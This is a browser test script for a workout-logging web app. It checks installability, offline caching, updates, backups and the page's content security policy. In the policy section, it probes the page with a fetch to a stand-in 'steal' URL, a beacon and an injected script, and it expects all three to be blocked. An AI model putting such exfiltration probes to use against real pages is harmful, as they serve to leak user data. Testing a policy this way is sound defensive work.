// Checks for the hosted copy (site/, what GitHub Pages serves and a phone installs). Served here the way Pages serves
// it, under a sub-path (/lineup_app/). Covers: the install tags and manifest, the content policy (nothing blocked
// while using every page, nothing able to connect out), working offline after the first visit, photos kept for
// offline, a new version arriving by itself, the copy kept from before an update, and backups through the share
// sheet in the installed app.  Needs site/ built: python3 app.py --no-open --site
// node tools/check16.mjs [outdir for screenshots]
import { chromium, devices } from 'playwright';
import http from 'http';
import fs from 'fs';
import path from 'path';
import { execFileSync } from 'child_process';
const out = process.argv[2];
const SITE = path.resolve('site');
const errs = [];
let fail = 0; const ok = (n, c, x = '') => { if (!c) fail++; console.log(`${c ? 'ok  ' : 'FAIL'} ${n}${x ? '  → ' + x : ''}`); };
if (!fs.existsSync(path.join(SITE, 'index.html'))) { console.log('FAIL site/ is not built (python3 app.py --no-open --site)'); process.exit(1); }

// ---------- a static server like GitHub Pages ----------
const TYPES = { '.html': 'text/html; charset=utf-8', '.js': 'text/javascript', '.webmanifest': 'application/manifest+json', '.png': 'image/png', '.txt': 'text/plain' };
const server = http.createServer((req, res) => {
  const u = new URL(req.url, 'http://x');
  if (!u.pathname.startsWith('/lineup_app/')) { res.writeHead(404); return res.end(); }
  let f = path.join(SITE, decodeURIComponent(u.pathname.slice('/lineup_app/'.length)) || 'index.html');
  if (f.endsWith(path.sep)) f = path.join(f, 'index.html');
  if (!f.startsWith(SITE) || !fs.existsSync(f) || fs.statSync(f).isDirectory()) { res.writeHead(404); return res.end('not found'); }
  res.writeHead(200, { 'Content-Type': TYPES[path.extname(f)] || 'application/octet-stream', 'Cache-Control': 'max-age=600' });
  fs.createReadStream(f).pipe(res);
});
await new Promise(r => server.listen(0, '127.0.0.1', r));
const BASE = `http://127.0.0.1:${server.address().port}/lineup_app/`;

const b = await chromium.launch();
const ctx = await b.newContext({ ...devices['iPhone 15'], serviceWorkers: 'allow' });
// the installed app on an iPhone: navigator.standalone, and a share sheet that records what it was given
await ctx.addInitScript(() => {
  Object.defineProperty(navigator, 'standalone', { get: () => true });
  window.__shared = [];
  navigator.canShare = d => !!(d && d.files && d.files.length);
  navigator.share = async d => { window.__shared.push({ name: d.files[0].name, type: d.files[0].type, text: await d.files[0].text() }); };
  window.__csp = [];
  document.addEventListener('securitypolicyviolation', e => window.__csp.push(`${e.violatedDirective} ${e.blockedURI}`));
});
const p = await ctx.newPage();
p.on('pageerror', e => errs.push(`PAGEERROR ${e.message}`));
p.on('console', m => { if (m.type() === 'error' || /Content Security Policy/.test(m.text())) errs.push(`CONSOLE ${m.text()}`); });
const settle = (ms = 600) => p.waitForTimeout(ms);
const txt = async loc => (await loc.innerText()).replace(/\s+/g, ' ').trim();
const stored = () => p.evaluate(() => JSON.parse(localStorage.getItem('liftboard-state') || 'null'));

// ---------- install tags and manifest ----------
await p.goto(BASE + '#split'); await p.waitForSelector('.page-head'); await settle(1200);
const head = await p.evaluate(() => ({
  manifest: document.querySelector('link[rel="manifest"]')?.getAttribute('href'),
  touch: document.querySelector('link[rel="apple-touch-icon"]')?.getAttribute('href'),
  capable: document.querySelector('meta[name="apple-mobile-web-app-capable"]')?.content,
  bar: document.querySelector('meta[name="apple-mobile-web-app-status-bar-style"]')?.content,
  title: document.querySelector('meta[name="apple-mobile-web-app-title"]')?.content,
  viewport: document.querySelector('meta[name="viewport"]')?.content,
  csp: document.querySelector('meta[http-equiv="Content-Security-Policy"]')?.content || '',
  cspFirst: document.head.firstElementChild.nextElementSibling?.getAttribute('http-equiv'),
  robots: document.querySelector('meta[name="robots"]')?.content,
  referrer: document.querySelector('meta[name="referrer"]')?.content,
}));
ok('the page has the iPhone install tags (icon, full screen, see-through status bar, title)', head.manifest === 'manifest.webmanifest' && head.touch === 'icons/apple-touch-icon.png' && head.capable === 'yes' && head.bar === 'black-translucent' && head.title === 'Lineup' && /viewport-fit=cover/.test(head.viewport), JSON.stringify(head));
const man = await (await p.request.get(BASE + 'manifest.webmanifest')).json();
ok('the manifest: Lineup, standalone, starts and stays in /lineup_app/', man.name === 'Lineup' && man.display === 'standalone' && man.start_url === './' && man.scope === './' && man.background_color === '#07080c');
const icons = [];
for (const src of [...man.icons.map(i => i.src), 'icons/apple-touch-icon.png']) {
  const r = await p.request.get(BASE + src); const buf = await r.body();
  icons.push({ src, ok: r.ok(), png: buf.slice(1, 4).toString() === 'PNG', w: buf.readUInt32BE(16), h: buf.readUInt32BE(20) });
}
ok('every icon is there at its size (192, 512, 180 for iPhone)', icons.every(i => i.ok && i.png) && icons.find(i => i.src === 'icons/icon-192.png').w === 192 && icons.find(i => i.src === 'icons/icon-512.png').w === 512 && icons.find(i => i.src.includes('apple')).w === 180, JSON.stringify(icons));
ok('it asks search engines to stay away (robots.txt and the page)', head.robots === 'noindex, nofollow' && /Disallow: \//.test(await (await p.request.get(BASE + 'robots.txt')).text()));

// ---------- the content policy ----------
ok('the content policy is the first thing in the page (before any script)', head.cspFirst === 'Content-Security-Policy');
ok('… it allows no inline code but the page’s own (by hash), no connections, no frames, no forms',
  /default-src 'none'/.test(head.csp) && /script-src 'sha256-[^']+' 'sha256-[^']+' blob:;/.test(head.csp) && !/unsafe-inline[^;]*;?\s*$/.test(head.csp.split('script-src')[1].split(';')[0])
  && /connect-src 'none'/.test(head.csp) && /frame-src 'none'/.test(head.csp) && /form-action 'none'/.test(head.csp) && /base-uri 'none'/.test(head.csp) && head.referrer === 'no-referrer', head.csp.slice(0, 160));
const blocked = await p.evaluate(async () => {
  const r = {};
  try { await fetch('https://example.com/steal?x=1'); r.fetch = 'sent'; } catch (e) { r.fetch = 'blocked'; }
  try { const s = document.createElement('script'); s.textContent = 'window.__injected = 1'; document.body.append(s); r.inline = window.__injected ? 'ran' : 'blocked'; } catch (e) { r.inline = 'blocked'; }
  // a beacon reports "queued" either way; the policy's block shows up as a violation
  if (navigator.sendBeacon) navigator.sendBeacon('https://example.com/b', 'x');
  await new Promise(res => setTimeout(res, 400));
  r.beacon = window.__csp.some(v => /^connect-src https:\/\/example\.com\/b/.test(v)) ? 'blocked' : 'sent';
  return r;
});
ok('injected code can’t run and the page can’t send data anywhere (fetch, beacon)', blocked.fetch === 'blocked' && blocked.inline === 'blocked' && blocked.beacon === 'blocked', JSON.stringify(blocked));
await p.evaluate(() => { window.__csp = []; });
errs.length = 0;   // the probes above were blocked on purpose

// ---------- using it: every page, with nothing blocked ----------
await p.locator('.split-empty button', { hasText: 'Load an example' }).click(); await settle(1000);
for (const pg of ['favorites', 'track', 'trends', 'table', 'science', 'split']) { await p.evaluate(h => { location.hash = h; }, pg); await settle(900); }
await p.locator('.lane[data-day="0"] .lane-add').click(); await settle(500); await p.keyboard.press('Escape'); await settle(300);
await p.evaluate(() => { location.hash = 'track'; }); await settle(900);
const sets = p.locator('.tcard').first().locator('.tc-sets input');
await sets.nth(0).fill('71.5'); await sets.nth(1).fill('11'); await settle(700);
await p.locator('.tcard .tc-id').first().click(); await settle(1500);
const photoOk = await p.locator('.sheet .photo img').first().evaluate(img => new Promise(res => { const t0 = performance.now(); (function w() { if (img.complete && img.naturalWidth > 0) res(true); else if (performance.now() - t0 > 8000) res(false); else setTimeout(w, 100); })(); })).catch(() => false);
ok('an exercise photo loads from the exercise database', photoOk);
await p.keyboard.press('Escape'); await settle(500);
const csp = await p.evaluate(() => window.__csp);
ok('nothing the app does is blocked by the policy (every page, the picker, logging, details, photos)', csp.length === 0 && !errs.some(e => /Content Security Policy|PAGEERROR/.test(e)), csp.concat(errs).slice(0, 4).join(' | '));
ok('in the installed app the status reads “Saved” and the menu says the data lives on this device', await txt(p.locator('#save-status')) === 'Saved' && await (async () => { await p.locator('#save-status').click(); await settle(400); const m = await txt(p.locator('.pop')); await p.keyboard.press('Escape'); await settle(300); return /Your data lives on this device/.test(m); })());
if (out) { await p.mouse.move(2, 2); await settle(300); await p.screenshot({ path: `${out}/h1-track.png` }); }

// ---------- backups through the share sheet ----------
await p.locator('#save-status').click(); await settle(400);
await p.locator('.pop .opt', { hasText: 'Save a backup file' }).click(); await settle(500);
const shared = await p.evaluate(() => window.__shared);
ok('“Save a backup file” hands the file to the share sheet (Save to Files, AirDrop…)', shared.length === 1 && /^lineup-\d{4}-\d{2}-\d{2}\.json$/.test(shared[0].name) && JSON.parse(shared[0].text).log.length > 0, JSON.stringify(shared.map(s => s.name)));

// ---------- offline ----------
const reg = await p.evaluate(async () => { const r = await navigator.serviceWorker.ready; return { scope: r.scope, active: !!r.active }; });
ok('a service worker is installed for /lineup_app/', reg.active && reg.scope === BASE, JSON.stringify(reg));
await p.reload(); await p.waitForSelector('.page-head'); await settle(900);
ok('… and controls the app after the first reload', await p.evaluate(() => !!navigator.serviceWorker.controller));
const cached = await p.evaluate(async () => { const out = {}; for (const k of await caches.keys()) out[k] = (await (await caches.open(k)).keys()).map(r => new URL(r.url).pathname); return out; });
const shell = Object.keys(cached).find(k => k.startsWith('lineup-shell-'));
ok('the app’s files are kept on the device, and the photo just seen', shell && ['/lineup_app/', '/lineup_app/index.html', '/lineup_app/manifest.webmanifest', '/lineup_app/icons/apple-touch-icon.png'].every(f => cached[shell].includes(f)) && (cached['lineup-photos'] || []).length >= 1, JSON.stringify(cached).slice(0, 300));
await ctx.setOffline(true);
await p.goto(BASE + '#track'); await p.waitForSelector('.page-head'); await settle(1200);
ok('with no signal it still opens, with your sets', await p.locator('.tcard').count() > 0 && (await stored()).log.some(e => e.sets.some(x => x.w === 71.5 && x.r === 11)));
await p.locator('.tcard .tc-id').first().click(); await settle(1500);
const offPhoto = await p.locator('.sheet .photo img').first().evaluate(img => new Promise(res => { const t0 = performance.now(); (function w() { if (img.complete && img.naturalWidth > 0) res(true); else if (performance.now() - t0 > 5000) res(false); else setTimeout(w, 100); })(); })).catch(() => false);
ok('… and the photo you’d already seen shows offline', offPhoto);
await p.keyboard.press('Escape'); await settle(400);
const s2 = p.locator('.tcard').nth(1).locator('.tc-sets input');
await s2.nth(0).fill('56.5'); await s2.nth(1).fill('9'); await settle(700);
ok('logging offline saves as usual', (await stored()).log.some(e => e.sets.some(x => x.w === 56.5 && x.r === 9)));
await ctx.setOffline(false);

// ---------- a new version arrives by itself ----------
const oldBuild = await p.evaluate(() => window.LB_BUILD);
execFileSync('python3', ['app.py', '--no-open', '--site'], { stdio: 'ignore' });
const newBuild = +fs.readFileSync(path.join(SITE, 'sw.js'), 'utf8').match(/const VERSION = '(\d+)'/)[1];
await p.evaluate(async () => { const r = await navigator.serviceWorker.getRegistration(); await r.update(); });
const took = await p.evaluate(() => new Promise(res => { const t = setTimeout(() => res(false), 15000); navigator.serviceWorker.addEventListener('controllerchange', () => { clearTimeout(t); res(true); }, { once: true }); }));
ok('a new version downloads in the background and takes over', took && newBuild > oldBuild, `${took} ${oldBuild} → ${newBuild}`);
ok('… without reloading while you’re using the app', await p.evaluate(() => window.LB_BUILD) === oldBuild);
// leaving the app (switching away): it switches to the new version then
await Promise.all([p.waitForEvent('load', { timeout: 15000 }), p.evaluate(() => { Object.defineProperty(document, 'hidden', { configurable: true, get: () => true }); document.dispatchEvent(new Event('visibilitychange')); })]);
await p.waitForSelector('.page-head'); await settle(1200);
ok('leaving the app switches to the new version, with everything still there', await p.evaluate(() => window.LB_BUILD) === newBuild && (await stored()).log.some(e => e.sets.some(x => x.w === 56.5 && x.r === 9)));
const keys = await p.evaluate(async () => caches.keys());
ok('the old copy of the app is cleared away (photos kept)', keys.filter(k => k.startsWith('lineup-shell-')).length === 1 && keys.includes('lineup-shell-' + (await p.evaluate(() => window.LB_BUILD))) && keys.includes('lineup-photos'), keys.join(', '));

// ---------- the copy from before the update ----------
await p.locator('#save-status').click(); await settle(400);
const restore = p.locator('.pop .opt', { hasText: /Restore from before the .+ update/ });
ok('the status menu offers to put back the data from before the update', await restore.count() === 1);
const before = JSON.stringify((await stored()).log);
await p.keyboard.press('Escape'); await settle(300);
await p.evaluate(() => { location.hash = 'table'; }); await settle(800);
await p.evaluate(() => { location.hash = 'track'; }); await settle(800);
const t2 = p.locator('.tcard').nth(2).locator('.tc-sets input');
await t2.nth(0).fill('47.5'); await t2.nth(1).fill('13'); await settle(700);
ok('(a set logged after the update)', (await stored()).log.some(e => e.sets.some(x => x.w === 47.5 && x.r === 13)));
await p.locator('#save-status').click(); await settle(400);
await p.locator('.pop .opt', { hasText: /Restore from before the .+ update/ }).click(); await settle(700);
const after = (await stored()).log;
ok('restoring puts the data back as the old version left it', JSON.stringify(after) === before && !after.some(e => e.sets.some(x => x.w === 47.5 && x.r === 13)),
  JSON.stringify({ before: JSON.parse(before).length, after: after.length, snap: await p.evaluate(() => { const s = JSON.parse(localStorage.getItem('liftboard-before-update')); return s && { at: s.at, n: JSON.parse(s.raw).log.length }; }) }));
await p.locator('.toast .btn', { hasText: 'Undo' }).click(); await settle(700);
ok('… and Undo brings the newer data back', (await stored()).log.some(e => e.sets.some(x => x.w === 47.5 && x.r === 13)));

// ---------- Lineup.html as a file is untouched by all this ----------
const fp = await (await b.newContext()).newPage();
await fp.goto('file://' + path.resolve('Lineup.html') + '#split'); await fp.waitForSelector('.page-head'); await fp.waitForTimeout(800);
ok('Lineup.html opened as a file: no manifest, no service worker, “Saved in this browser”', await fp.evaluate(async () => !document.querySelector('link[rel="manifest"]') && !('serviceWorker' in navigator && (await navigator.serviceWorker.getRegistrations?.().catch(() => [])))?.length) && (await fp.locator('#save-status').innerText()).replace(/\s+/g, ' ').trim() === 'Saved in this browser');

console.log(errs.length ? errs.slice(0, 10).join('\n') : 'no page errors');
await b.close(); server.close();
process.exit(fail || errs.length ? 1 : 0);
